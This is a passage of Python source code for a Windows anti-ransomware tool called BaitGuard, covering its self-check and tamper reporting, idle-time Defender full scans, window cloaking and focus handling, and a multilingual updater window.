    # failures repeat every 15 s until fixed: report them once an hour, repairs every time
    if fixed in ("broken", "nostart") and not watcher._once(("watch-service", fixed), ttl=3600):
        fixed = None
    elif fixed is None:  # healthy again: a new failure later is reported at once
        for k in ("broken", "nostart"):
            watcher.once.pop(("watch-service", k), None)
    if fixed:
        problems.append(("BaitGuard-Waechter", watch_fix_text(fixed), True))
    if tamper_protection_off() and watcher._once(("tamper", datetime.date.today())):
        problems.append(("Defender-Manipulationsschutz", "ist aus - Schadsoftware mit Admin-Rechten kann Defender "
                         "abschalten. Einschalten: Windows-Sicherheit > Viren- und Bedrohungsschutz > Einstellungen", True))
    for name in check_foreign_edits((SETTINGS_FILE, ALLOWED)):
        problems.append((name, "wurde von aussen geaendert - zurueckgesetzt", True))
    if watcher.sysmon_sub:  # admin malware likes to stop/remove Sysmon: then process monitoring would be blind
        alive = sysmon_running(psutil)
        if not alive and watcher.sysmon_alive:
            problems.append(("Sysmon", "laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", True))
        watcher.sysmon_alive = alive
    for problem in problems:
        watcher.report(*problem)
    for extra in (audit_real_stores, audit_user_dirs, lambda w: idle_full_scan(w, psutil)):
        try:  # extra checks must not abort the self-check
            extra(watcher)
        except Exception as e:
            log(f"Zusatzpruefung fehlgeschlagen: {e!r}")
    mark_seen(datetime.datetime.now(datetime.timezone.utc))


class _LastInput(ctypes.Structure):
    _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]


def idle_seconds():
    li = _LastInput(ctypes.sizeof(_LastInput), 0)
    if not ctypes.windll.user32.GetLastInputInfo(ctypes.byref(li)):
        return 0
    return ((ctypes.windll.kernel32.GetTickCount() - li.dwTime) & 0xFFFFFFFF) / 1000


def fullscreen_app():
    """Fullscreen game/presentation in the foreground? Unclear -> yes (better not scan)."""
    state = ctypes.c_int(0)
    if ctypes.windll.shell32.SHQueryUserNotificationState(ctypes.byref(state)) != 0:
        return True
    return state.value in (2, 3, 4)  # BUSY, D3D fullscreen, presentation


def foreground_busy(psutil):
    """Is the foreground window computing (game with controller, video)? GetLastInputInfo does not see gamepads."""
    pid = ctypes.c_ulong(0)
    ctypes.windll.user32.GetWindowThreadProcessId(ctypes.windll.user32.GetForegroundWindow(), ctypes.byref(pid))
    try:
        return bool(pid.value) and psutil.Process(pid.value).cpu_percent(interval=1) > 5
    except psutil.Error:
        return False


def last_full_scan():
    r = powershell("$t=(Get-MpComputerStatus -ErrorAction Stop).FullScanEndTime;"
                   "if ($t) { $t.ToUniversalTime().ToString('o') }", ("Defender",),
                   capture_output=True, text=True, check=True, timeout=120, creationflags=subprocess.CREATE_NO_WINDOW)
    out = r.stdout.strip()
    return datetime.datetime.fromisoformat(out[:26]).replace(tzinfo=datetime.timezone.utc) if out else None


def idle_full_scan(watcher, psutil):
    """A Defender full scan once a month - only when nobody sits at the PC (games should not stutter)."""
    if not SETTINGS["full_scan"]:
        return
    batt = psutil.sensors_battery()
    if (FULL_SCAN["running"] or not os.path.isfile(MPCMDRUN) or idle_seconds() < 900 or fullscreen_app()
            or batt is not None and not batt.power_plugged or foreground_busy(psutil)):
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    if time.time() - FULL_SCAN["checked"] >= 3600:
        FULL_SCAN["checked"] = time.time()
        try:
            FULL_SCAN["last"] = last_full_scan()
        except (OSError, ValueError, subprocess.SubprocessError) as e:
            FULL_SCAN["last"] = now  # unknown: better not scan, ask again in an hour
            log(f"Defender-Status nicht lesbar: {e!r}")
    if full_scan_due(FULL_SCAN["last"], now, SETTINGS["full_scan_days"]):
        FULL_SCAN["running"] = True
        threading.Thread(target=run_full_scan, args=(watcher,), daemon=True).start()


def run_full_scan(watcher):
    import psutil
    log("Monatlicher Defender-Vollscan gestartet (PC ist unbenutzt)")
    try:
        p = subprocess.Popen([MPCMDRUN, "-Scan", "-ScanType", "2"], stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW)
        while p.poll() is None and not STOPPING.wait(5):
            if idle_seconds() < 60 or fullscreen_app() or foreground_busy(psutil):  # user is back: do not slow down the PC
                subprocess.run([MPCMDRUN, "-Scan", "-Cancel"], capture_output=True,
                               creationflags=subprocess.CREATE_NO_WINDOW)
                log("Defender-Vollscan abgebrochen - PC wird wieder benutzt, naechster Versuch im Leerlauf")
                return
        if p.returncode == 2:
            watcher.report("Defender-Vollscan", "hat Schadsoftware gefunden und entfernt - Details in "
                                                "Windows-Sicherheit > Schutzverlauf")
        else:
            log(f"Defender-Vollscan beendet (Code {p.returncode})")
        FULL_SCAN["last"] = datetime.datetime.now(datetime.timezone.utc)  # also on error: next time only in 30 days
    finally:
        FULL_SCAN["running"] = False


# ---------------------------------------------------------------- user interface

BG, CARD, FG, MUTED, RED, GREEN = "#0f1115", "#1a1d24", "#e8eaf0", "#8a90a0", "#ff4d5e", "#3ddc84"


def other_instance_running():
    """Is another BaitGuard really running? (Malware could also have created the mutex.)"""
    import psutil
    me = os.getpid()
    exes = {os.path.normcase(sys.executable), os.path.normcase(OWN_EXE)}  # also: copy started from dist_new
    svc = watch_service_pid()  # the watch service is the same exe, but no protection instance
    for p in psutil.process_iter(["exe", "pid", "create_time"]):
        if p.info["pid"] not in (me, svc) and p.info["exe"] and os.path.normcase(p.info["exe"]) in exes:
            if not getattr(sys, "frozen", False):
                try:  # development mode: count only python processes with this script
                    if not any(a.endswith("baitguard.py") for a in p.cmdline()):
                        continue
                except psutil.Error:
                    continue
            # Suspended/hung BaitGuard (e.g. suspended by admin): no longer ticks -> replace it.
            # Only in the finished build and only once the other process has run longer than HEARTBEAT_STALE
            # (otherwise the per-minute task would kill an instance that is just starting = flapping).
            if (getattr(sys, "frozen", False) and not heartbeat_fresh()
                    and time.time() - (p.info["create_time"] or 0) > HEARTBEAT_STALE
                    and not (time.sleep(30) or heartbeat_fresh())):  # just woke from sleep: give it one beat
                try:
                    p.kill()
                    log(f"Haengende/angehaltene Instanz (PID {p.info['pid']}) ersetzt - Schutz uebernimmt diese Instanz")
                    continue
                except psutil.Error:
                    pass
            return True
    return False


def msgbox(text, flags=0x10):
    """Windows message box (always on top). 0x10 = error, 0x40 = info."""
    return ctypes.windll.user32.MessageBoxW(None, text, "BaitGuard", flags | 0x40000)


WIN_LANG = {0x07: "de", 0x09: "en", 0x0A: "es", 0x0C: "fr", 0x10: "it", 0x13: "nl", 0x16: "pt", 0x15: "pl", 0x1F: "tr", 0x19: "ru"}


def ui_lang():
    """Windows language if BaitGuard supports it, else English."""
    return WIN_LANG.get(ctypes.windll.kernel32.GetUserDefaultUILanguage() & 0x3FF, "en")


def cur_lang():
    """Chosen language, for "auto" the one of Windows."""
    return SETTINGS["language"] if SETTINGS["language"] != "auto" else ui_lang()


# message boxes outside the dashboard: (update in wrong place, baits failed, start from Explorer)
MSG_KEYS = ("update_place", "baits_failed", "start_explorer")
MSG_TEXT = {lang: dict(zip(MSG_KEYS, texts, strict=True)) for lang, texts in {
    "de": ("Update abgebrochen: BaitGuard.exe liegt nicht an einem erlaubten Ort.",
           "Köder konnten nicht ausgelegt werden:",
           "BaitGuard bitte per Doppelklick im Explorer starten, nicht aus einer anderen App heraus."),
    "en": ("Update cancelled: BaitGuard.exe is not in an allowed location.",
           "Baits could not be planted:",
           "Please start BaitGuard with a double-click in Explorer, not from another app."),
    "es": ("Actualización cancelada: BaitGuard.exe no está en una ubicación permitida.",
           "No se pudieron colocar los cebos:",
           "Inicia BaitGuard con doble clic en el Explorador, no desde otra aplicación."),
    "fr": ("Mise à jour annulée : BaitGuard.exe n'est pas à un emplacement autorisé.",
           "Les appâts n'ont pas pu être placés :",
           "Lancez BaitGuard par un double-clic dans l'Explorateur, pas depuis une autre application."),
    "it": ("Aggiornamento annullato: BaitGuard.exe non si trova in una posizione consentita.",
           "Impossibile posizionare le esche:",
           "Avvia BaitGuard con un doppio clic in Esplora file, non da un'altra app."),
    "nl": ("Update geannuleerd: BaitGuard.exe staat niet op een toegestane locatie.",
           "Lokbestanden konden niet worden geplaatst:",
           "Start BaitGuard met een dubbelklik in Verkenner, niet vanuit een andere app."),
    "pt": ("Atualização cancelada: BaitGuard.exe não está em um local permitido.",
           "Não foi possível colocar as iscas:",
           "Inicie o BaitGuard com um clique duplo no Explorador, não a partir de outro aplicativo."),
    "pl": ("Aktualizacja przerwana: BaitGuard.exe nie znajduje się w dozwolonym miejscu.",
           "Nie udało się rozmieścić przynęt:",
           "Uruchom BaitGuard dwuklikiem w Eksploratorze, nie z innej aplikacji."),
    "tr": ("Güncelleme iptal edildi: BaitGuard.exe izin verilen bir konumda değil.",
           "Yemler yerleştirilemedi:",
           "BaitGuard'ı başka bir uygulamadan değil, Dosya Gezgini'nde çift tıklayarak başlatın."),
    "ru": ("Обновление отменено: BaitGuard.exe находится в недопустимом месте.",
           "Не удалось разместить приманки:",
           "Запустите BaitGuard двойным щелчком в Проводнике, а не из другого приложения."),
}.items()}


def say(key):
    """Message box text in the UI language (English if the language is unknown)."""
    try:
        lang = cur_lang()
    except Exception:  # settings not loaded yet
        lang = ui_lang()
    return MSG_TEXT.get(lang, MSG_TEXT["en"])[key]


WEEKLY_HITS = ("EINGEFROREN", "BEENDET", "MANIPULATION", "ABGEWEHRT", "nur gewarnt", "nachgemeldet", "Explorer neu gestartet")


def weekly_summary(lines, now):
    """(harmless accesses, hits) of the last 7 days from the events.log lines."""
    since = now - datetime.timedelta(days=7)
    infos = hits = 0
    for line in lines:
        try:
            t = datetime.datetime.strptime(line[:19], "%Y-%m-%d %H:%M:%S")
        except ValueError:
            continue
        if t < since:
            continue
        rest = line[21:]
        if rest.startswith(("Info:", "INFO:")):
            infos += 1
        elif rest.startswith(WEEKLY_HITS):
            hits += 1
    return infos, hits


def weekly_due(now):
    """Is a weekly report due? First call: only remember the start time (first report in 7 days)."""
    try:
        with open(WEEKLY) as f:
            last = datetime.datetime.fromisoformat(f.read().strip())
        if now - last < datetime.timedelta(days=7):
            return False
    except (OSError, ValueError):
        last = None
    with open(WEEKLY, "w") as f:
        f.write(now.isoformat())
    return last is not None


# ---------------------------------------------------------------- window without Windows title bar
_KEEP = []  # callback functions must never be freed by the garbage collector (otherwise crash)
def webview_errors_to_log():
    """pywebview only logs a failed WebView2 start (then the window never loads, seen once: ready after 52 s).
    Put its errors into events.log so the cause shows up."""
    import logging

    class ToLog(logging.Handler):
        def emit(self, rec):
            # first line only: an aborted load (E_ABORT on every restart) brings a whole .NET stack trace
            log(f"Fenster (WebView2): {rec.getMessage().strip().splitlines()[0][:300] if rec.getMessage().strip() else ''}")
    h = ToLog(logging.ERROR)
    logging.getLogger("pywebview").addHandler(h)


def _cloak(win, on):
    """DWM cloaking: the window exists and WebView2 draws, but it is not visible (no black flash)."""
    h = ctypes.c_void_p(win.native.Handle.ToInt64())
    dwm = ctypes.windll.dwmapi
    dwm.DwmSetWindowAttribute(h, 3, ctypes.byref(ctypes.c_int(1)), 4)  # without fade-in/out animation
    dwm.DwmSetWindowAttribute(h, 13, ctypes.byref(ctypes.c_int(1 if on else 0)), 4)  # DWMWA_CLOAK


def taskbar_button(win, on):
    """Remove/restore the taskbar button of a visible (only cloaked) window: cloaking alone leaves it there."""
    ole = ctypes.windll.ole32
    ole.CoInitialize(None)
    clsid, iid, obj = (ctypes.c_byte * 16)(), (ctypes.c_byte * 16)(), ctypes.c_void_p()
    ole.CLSIDFromString("{56FDF344-FD6D-11d0-958A-006097C9A090}", clsid)  # CLSID_TaskbarList
    ole.CLSIDFromString("{56FDF342-FD6D-11d0-958A-006097C9A090}", iid)  # IID_ITaskbarList
    if ole.CoCreateInstance(clsid, None, 1, iid, ctypes.byref(obj)) != 0:
        raise OSError("TaskbarList not available")
    vt = ctypes.cast(ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0], ctypes.POINTER(ctypes.c_void_p))
    call = lambda i, *a: ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_void_p, *[ctypes.c_void_p] * len(a))(vt[i])(obj, *a)
    try:
        call(3)  # HrInit
        call(4 if on else 5, ctypes.c_void_p(win.native.Handle.ToInt64()))  # AddTab / DeleteTab
    finally:
        call(2)  # Release


def park(win, on):
    """Hide/show the dashboard via DWM cloaking instead of hide(): WebView2 keeps its finished image and is
    there right away when opened (after hide() it was black for ~1 s). The page pauses itself meanwhile (window.__bgPause)."""
    _cloak(win, on)
    try:
        taskbar_button(win, not on)
    except Exception as e:
        log(f"Taskleisten-Knopf nicht umgeschaltet: {e!r}")


def native_confirm(text):
    """Yes/No as a real Windows dialog of this admin process. The window page runs in WebView2 as the normal user
    (Medium integrity) and could be steered by injected code; UIPI stops normal programs from clicking in here."""
    flags = 0x4 | 0x30 | 0x100 | 0x10000 | 0x40000  # YESNO, ICONWARNING, DEFBUTTON2 (No), SETFOREGROUND, TOPMOST
    return ctypes.windll.user32.MessageBoxW(None, text, "BaitGuard", flags) == 6  # IDYES


def pass_focus(win):
    """A cloaked window must not keep keyboard focus: hand it to the next visible window."""
    u = ctypes.WinDLL("user32")
    u.GetForegroundWindow.restype = u.GetWindow.restype = ctypes.c_void_p
    u.GetWindow.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    u.IsWindowVisible.argtypes = u.IsIconic.argtypes = u.GetWindowTextLengthW.argtypes = [ctypes.c_void_p]
    u.SetForegroundWindow.argtypes = [ctypes.c_void_p]
    me = win.native.Handle.ToInt64()
    if u.GetForegroundWindow() != me:
        return
    h = me
    for _ in range(500):
        h = u.GetWindow(h, 2)  # GW_HWNDNEXT
        if not h:
            break
        cloaked = ctypes.c_int(0)
        ctypes.windll.dwmapi.DwmGetWindowAttribute(ctypes.c_void_p(h), 14, ctypes.byref(cloaked), 4)  # DWMWA_CLOAKED
        if (u.IsWindowVisible(h) and not u.IsIconic(h) and not cloaked.value and u.GetWindowTextLengthW(h)
                and not u.GetWindow(h, 4)):  # GW_OWNER: no child windows/tooltips
            u.SetForegroundWindow(h)
            break


def send_back(win):
    """Window to the very bottom of the Z order without activating it, focus back to the app the user is in."""
    u = ctypes.WinDLL("user32")
    u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_uint]
    u.SetWindowPos(win.native.Handle.ToInt64(), ctypes.c_void_p(1), 0, 0, 0, 0, 0x13)  # HWND_BOTTOM, NOMOVE|NOSIZE|NOACTIVATE
    pass_focus(win)


def list_only(action, open_windows):
    """Alarm needs no window of its own: program already gone (nothing to decide) and a warning is open anyway.
    Each window starts a browser view; 70 alarms in a few minutes burdened the graphics card next to a game."""
    return action == "Programm war schon beendet" and open_windows > 0


def show_inactive(win):
    """win.show() without taking focus from the running game. pywebview's show() calls Activate() after Show(),
    which WS_EX_NOACTIVATE does not stop: so only Show(), on the window thread. Raw ShowWindow is not enough,
    WebView2 does not notice it and would stay empty."""
    from System import Func, Type
    f = win.native
    h = ctypes.c_void_p(f.Handle.ToInt64())
    u = ctypes.WinDLL("user32")
    u.GetWindowLongPtrW.restype = ctypes.c_ssize_t
    u.GetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int]
    u.SetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_ssize_t]

    def run():
        ex = u.GetWindowLongPtrW(h, -20)  # GWL_EXSTYLE
        u.SetWindowLongPtrW(h, -20, ex | 0x08000000)  # WS_EX_NOACTIVATE
        try:
            f.Show()
        finally:
            u.SetWindowLongPtrW(h, -20, ex)
    f.Invoke(Func[Type](run))


def show_cloaked(win, fallback, back=False):
    """Open a window (created with hidden=True) cloaked; bring_in shows it as soon as the content is drawn.
    Hidden, WebView2 draws nothing; uncloaked it would be black for ~1 s. fallback: show at the latest then.
    back: open behind all other windows (alarm windows in test kits)."""
    def run():
        for _ in range(6000):  # cold start of the .exe (loading .NET) can take many seconds
            if win.native is not None or getattr(win, "bg_gone", False):
                break
            time.sleep(0.01)
        if win_gone(win):  # pushed out by newer alarms before it was even shown
            return
        try:
            _cloak(win, True)
        except Exception as e:
            log(f"Fenster nicht getarnt: {e!r}")
        try:  # hidden, WebView2 never loads the page: without showing it everything waits forever
            try:
                show_inactive(win)
            except Exception:
                win.show()  # an alarm that takes the focus beats no alarm
        except Exception as e:
            log(f"Fenster nicht gezeigt: {e!r}")
        if back and not win_gone(win):
            try:
                send_back(win)
            except Exception as e:
                log(f"Fenster nicht nach hinten: {e!r}")
        time.sleep(fallback)
        bring_in(win)  # safety net: an alarm must appear even if the page never reports ready
    threading.Thread(target=run, daemon=True).start()


def win_gone(win):
    """Closed by BaitGuard (flag set before destroy) or form already disposed: never touch it again."""
    try:
        return getattr(win, "bg_gone", False) or (win.native is not None and win.native.IsDisposed)
    except Exception:
        return True


def bring_in(win):
    try:
        if win.native is not None and not win_gone(win):
            _cloak(win, False)
    except Exception as e:
        log(f"Fenster nicht enttarnt: {e!r}")


def resizable_frameless(win):
    """Window without Windows bar (the page draws it itself in the design), but with edge dragging, maximize
    and snapping: frame style back on, remove the gray top frame band via WM_NCCALCSIZE."""
    import ctypes.wintypes as wt

    class NCCALC(ctypes.Structure):
        _fields_ = [("rgrc", wt.RECT * 3), ("lppos", ctypes.c_void_p)]

    def apply():
        try:
            u = ctypes.WinDLL("user32", use_last_error=True)  # own function objects: other calls stay untouched
            u.GetWindowLongPtrW.restype = u.SetWindowLongPtrW.restype = ctypes.c_ssize_t
            u.GetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int]
            u.SetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_ssize_t]
            u.CallWindowProcW.restype = ctypes.c_ssize_t
            u.CallWindowProcW.argtypes = [ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t]
            u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int,
                                       ctypes.c_int, ctypes.c_uint]
            u.IsZoomed.argtypes = [ctypes.c_void_p]
            hwnd = win.native.Handle.ToInt64()
            old = u.GetWindowLongPtrW(hwnd, -4)  # GWLP_WNDPROC

            def proc(h, msg, wp, lp):
                try:
                    if msg == 0x83 and wp:  # WM_NCCALCSIZE: window area = page area, no band on top
                        p = ctypes.cast(lp, ctypes.POINTER(NCCALC)).contents
                        top = p.rgrc[0].top
                        r = u.CallWindowProcW(old, h, msg, wp, lp)
                        if not u.IsZoomed(h):  # when maximized Windows subtracts the screen edge itself
                            p.rgrc[0].top = top
                        return r
                except Exception:
                    pass
                return u.CallWindowProcW(old, h, msg, wp, lp)

            WNDPROC = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t)
            cb = WNDPROC(proc)
            _KEEP.append(cb)
            style = u.GetWindowLongPtrW(hwnd, -16)  # GWL_STYLE: + THICKFRAME | MAXIMIZEBOX | MINIMIZEBOX
            u.SetWindowLongPtrW(hwnd, -16, style | 0x40000 | 0x10000 | 0x20000)
            u.SetWindowLongPtrW(hwnd, -4, ctypes.cast(cb, ctypes.c_void_p).value)
            u.SetWindowPos(hwnd, None, 0, 0, 0, 0, 0x27)  # NOMOVE | NOSIZE | NOZORDER | FRAMECHANGED
            ctypes.windll.dwmapi.DwmSetWindowAttribute(ctypes.c_void_p(hwnd), 3, ctypes.byref(ctypes.c_int(1)), 4)  # no fade-in/out effect when opening
        except Exception as e:
            log(f"Fensterrahmen nicht angepasst: {e!r}")
    win.events.loaded += apply


# ---------------------------------------------------------------- update window (instead of a black CMD window)
# Order: title, stop protection, replace files, update monitoring, start, done, error, close
UPDATER_TEXT = {
    "en": ("Updating BaitGuard", "Stopping protection", "Replacing files", "Updating monitoring", "Starting BaitGuard",
           "Done - BaitGuard is running", "Update failed", "Close"),
    "de": ("BaitGuard wird aktualisiert", "Schutz wird beendet", "Dateien werden ersetzt", "Überwachung wird aktualisiert",
           "BaitGuard wird gestartet", "Fertig – BaitGuard läuft", "Update fehlgeschlagen", "Schließen"),
    "es": ("Actualizando BaitGuard", "Deteniendo la protección", "Reemplazando archivos", "Actualizando la supervisión",
           "Iniciando BaitGuard", "Listo: BaitGuard está en marcha", "Error en la actualización", "Cerrar"),
    "fr": ("Mise à jour de BaitGuard", "Arrêt de la protection", "Remplacement des fichiers", "Mise à jour de la surveillance",
           "Démarrage de BaitGuard", "Terminé – BaitGuard est actif", "Échec de la mise à jour", "Fermer"),
    "it": ("Aggiornamento di BaitGuard", "Arresto della protezione", "Sostituzione dei file", "Aggiornamento del monitoraggio",
           "Avvio di BaitGuard", "Fatto – BaitGuard è attivo", "Aggiornamento non riuscito", "Chiudi"),
    "nl": ("BaitGuard wordt bijgewerkt", "Beveiliging wordt gestopt", "Bestanden worden vervangen", "Bewaking wordt bijgewerkt",
           "BaitGuard wordt gestart", "Klaar – BaitGuard draait", "Bijwerken mislukt", "Sluiten"),
    "pt": ("Atualizando o BaitGuard", "Parando a proteção", "Substituindo arquivos", "Atualizando o monitoramento",
           "Iniciando o BaitGuard", "Pronto – o BaitGuard está em execução", "Falha na atualização", "Fechar"),
    "pl": ("Aktualizacja BaitGuard", "Zatrzymywanie ochrony", "Zastępowanie plików", "Aktualizacja monitorowania",
           "Uruchamianie BaitGuard", "Gotowe – BaitGuard działa", "Aktualizacja nie powiodła się", "Zamknij"),
    "tr": ("BaitGuard güncelleniyor", "Koruma durduruluyor", "Dosyalar değiştiriliyor", "İzleme güncelleniyor",
           "BaitGuard başlatılıyor", "Tamam – BaitGuard çalışıyor", "Güncelleme başarısız", "Kapat"),
    "ru": ("Обновление BaitGuard", "Остановка защиты", "Замена файлов", "Обновление мониторинга",
           "Запуск BaitGuard", "Готово – BaitGuard работает", "Не удалось обновить", "Закрыть"),
}

# Buttons: pause, resume, stop, hint while paused, message after stop
UPDATER_BTN = {
    "en": ("Pause installation", "Resume installation", "Stop installation", "Paused - protection stays off until you resume or stop.",
           "Stopped - the old version is running again"),
    "de": ("Installation pausieren", "Installation fortsetzen", "Installation stoppen", "Pausiert – der Schutz bleibt aus, bis du fortsetzt oder stoppst.",
           "Gestoppt – die alte Version läuft wieder"),
    "es": ("Pausar instalación", "Reanudar instalación", "Detener instalación", "En pausa: la protección sigue apagada hasta que reanudes o detengas.",
           "Detenido: la versión anterior vuelve a funcionar"),
    "fr": ("Mettre en pause", "Reprendre l'installation", "Arrêter l'installation", "En pause : la protection reste coupée jusqu'à la reprise ou l'arrêt.",
           "Arrêté : l'ancienne version fonctionne à nouveau"),
    "it": ("Metti in pausa", "Riprendi installazione", "Interrompi installazione", "In pausa: la protezione resta spenta finché non riprendi o interrompi.",
           "Interrotto: la versione precedente è di nuovo attiva"),
    "nl": ("Installatie pauzeren", "Installatie hervatten", "Installatie stoppen", "Gepauzeerd – de beveiliging blijft uit tot je hervat of stopt.",
           "Gestopt – de oude versie draait weer"),
    "pt": ("Pausar instalação", "Retomar instalação", "Parar instalação", "Em pausa: a proteção fica desligada até você retomar ou parar.",
           "Parado: a versão antiga está em execução novamente"),
    "pl": ("Wstrzymaj instalację", "Wznów instalację", "Zatrzymaj instalację", "Wstrzymano – ochrona pozostaje wyłączona do wznowienia lub zatrzymania.",
           "Zatrzymano – stara wersja znów działa"),
    "tr": ("Kurulumu duraklat", "Kuruluma devam et", "Kurulumu durdur", "Duraklatıldı – devam edene veya durdurana kadar koruma kapalı kalır.",
           "Durduruldu – eski sürüm yeniden çalışıyor"),
    "ru": ("Приостановить установку", "Продолжить установку", "Остановить установку", "Пауза – защита выключена, пока вы не продолжите или не остановите.",
           "Остановлено – снова работает старая версия"),
}

UPDATER_HTML = r"""<!doctype html><html><head><meta charset="utf-8"><style>
:root{--bg:#070910;--text:#eef1fa;--muted:#9aa3b8;--green:#3ddc84;--red:#ff4d5e}
*{box-sizing:border-box}html,body{margin:0;height:100%}
body{background:var(--bg);color:var(--text);font-family:"Segoe UI Variable Text","Segoe UI",system-ui,sans-serif;overflow:hidden;user-select:none}
.aurora{position:fixed;inset:-20%;filter:blur(70px) saturate(140%);opacity:.75;pointer-events:none}
.aurora i{position:absolute;border-radius:50%}
.aurora i:nth-child(1){width:46vw;height:46vw;left:8%;top:6%;background:#2b5cff}
.aurora i:nth-child(2){width:38vw;height:38vw;right:6%;top:18%;background:#7a3cff}
.aurora i:nth-child(3){width:34vw;height:34vw;left:30%;bottom:0;background:#00c2a8}
.titlebar{position:relative;z-index:3;height:38px;display:flex;align-items:center;gap:8px;padding-left:14px;background:rgba(255,255,255,.04);border-bottom:1px solid rgba(255,255,255,.08)}
.titlebar span{font-size:12.5px;font-weight:600;color:var(--muted);flex:1}
.titlebar button{all:unset;display:none;width:46px;height:38px;place-items:center;font:10px "Segoe Fluent Icons","Segoe MDL2 Assets";color:var(--text)}
.titlebar button:hover{background:#e5384c}
.card{position:relative;z-index:2;margin:20px;padding:22px 24px;border-radius:22px;background:rgba(255,255,255,.07);border:1px solid rgba(255,255,255,.14);backdrop-filter:blur(24px) saturate(160%);box-shadow:0 10px 40px rgba(0,0,0,.35)}
h1{font-size:18px;margin:0 0 14px;font-weight:600}
.s{display:flex;align-items:center;gap:12px;padding:7px 0;color:var(--muted);font-size:14px}
.s.run,.s.ok{color:var(--text)}
.ic{width:20px;height:20px;border-radius:50%;border:2px solid rgba(255,255,255,.22);flex:none;display:grid;place-items:center;font-size:11px;font-weight:700;font-style:normal}
.run .ic{border-top-color:#5b8cff;animation:sp .8s linear infinite}
.pz .ic{animation:none;background:#ffb020;border-color:#ffb020}
.pz .ic::after{content:"";width:8px;height:9px;background:linear-gradient(90deg,#3a2600 0 3px,transparent 3px 5px,#3a2600 5px)}
.pz span{color:#ffb020}
.ok .ic{background:var(--green);border-color:var(--green);color:#06210f}.ok .ic::after{content:"\2713"}
.fail{color:var(--text)}.fail .ic{background:var(--red);border-color:var(--red);color:#fff}.fail .ic::after{content:"\2715"}
@keyframes sp{to{transform:rotate(360deg)}}
#msg{margin-top:12px;font-size:15px;font-weight:600;min-height:22px}#msg.ok{color:var(--green)}#msg.bad{color:var(--red)}#msg.warn{color:#ffb020;font-size:13.5px;font-weight:500}
#ctl{display:flex;gap:10px;margin-top:16px;flex-wrap:wrap}
#ctl button{all:unset;padding:8px 16px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px;font-weight:600;cursor:pointer}
#ctl button:hover{background:rgba(255,255,255,.2)}#ctl button.stop:hover{background:rgba(255,77,94,.5);border-color:rgba(255,77,94,.7)}#ctl button:disabled{opacity:.4;cursor:default}
#cl{all:unset;display:none;margin-top:12px;padding:8px 18px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px}
</style></head><body>
<div class="aurora"><i></i><i></i><i></i></div>
<div class="titlebar pywebview-drag-region"><svg width="16" height="16" viewBox="0 0 64 64"><path d="M32 4 58 14 54 40 32 60 10 40 6 14Z" fill="#3ddc84"/><path d="M20 32 29 41 45 23" fill="none" stroke="#070910" stroke-width="6"/></svg><span>BaitGuard</span><button id="tb-close" onmousedown="event.stopPropagation()" onclick="pywebview.api.close_win()">&#xE8BB;</button></div>
<div class="card"><h1 id="h"></h1><div id="steps"></div><div id="msg"></div><div id="ctl"><button id="bp"></button><button id="bs" class="stop"></button></div><button id="cl" onclick="pywebview.api.close_win()"></button></div>
<script>
function init(d){document.getElementById('h').textContent=d.title;var box=document.getElementById('steps');box.textContent='';
 d.labels.forEach(function(t,i){var r=document.createElement('div');r.className='s';r.id='s'+i;var ic=document.createElement('i');ic.className='ic';
  var sp=document.createElement('span');sp.textContent=t;r.append(ic,sp);box.append(r);});document.getElementById('cl').textContent=d.close;
 var bp=document.getElementById('bp'),bs=document.getElementById('bs');bp.textContent=d.btn[0];bs.textContent=d.btn[2];
 bp.onclick=function(){pywebview.api.pause_toggle().then(function(p){bp.textContent=p?d.btn[1]:d.btn[0];var m=document.getElementById('msg');m.textContent=p?d.btn[3]:'';m.className=p?'warn':'';PZ=p;document.querySelectorAll('.s.run').forEach(function(e){e.classList.toggle('pz',p);});});};
 bs.onclick=function(){bs.disabled=true;bp.disabled=true;pywebview.api.stop_install();};}
var PZ=false;
function step(i,st){document.getElementById('s'+i).className='s '+st+(PZ&&st=='run'?' pz':'');}
function fin(ok,txt){document.getElementById('ctl').style.display='none';var m=document.getElementById('msg');m.textContent=txt;m.className=ok?'ok':'bad';
 if(!ok){document.getElementById('tb-close').style.display='grid';document.getElementById('cl').style.display='inline-block';}}
</script></body></html>"""


def updater_mode(exe_dir):
    """Which folder does the updater run from? 'public' = admin-protected update folder, 'local' = own build in the
    user folder (development only), else None. Only our own folder counts: BaitGuard.exe --updater never
    installs a foreign directory, even if someone passes it to the call."""
    def norm(p):
        return os.path.normcase(os.path.abspath(p))
    d = norm(exe_dir)
    if d == norm(PROGRAM_DIR):
        return None
    if d == norm(os.path.join(APP_DIR, "update", "BaitGuard")):
        return "public"
    if d == norm(os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard", "dist_new", "BaitGuard")):
        return "local"
    return None


def run_updater():
    """Replaces Program Files with the folder this .exe runs from - with its own window instead of CMD."""
    for k in [k for k in os.environ if k.upper().startswith("WEBVIEW2_")]:
        del os.environ[k]
    import psutil
    import webview
    src = os.path.dirname(os.path.abspath(sys.executable))
    mode = updater_mode(src)
    if not mode:
        msgbox(say("update_place"))
        return
    repo = os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard")
    load_settings()
    T = UPDATER_TEXT.get(cur_lang(), UPDATER_TEXT["en"])
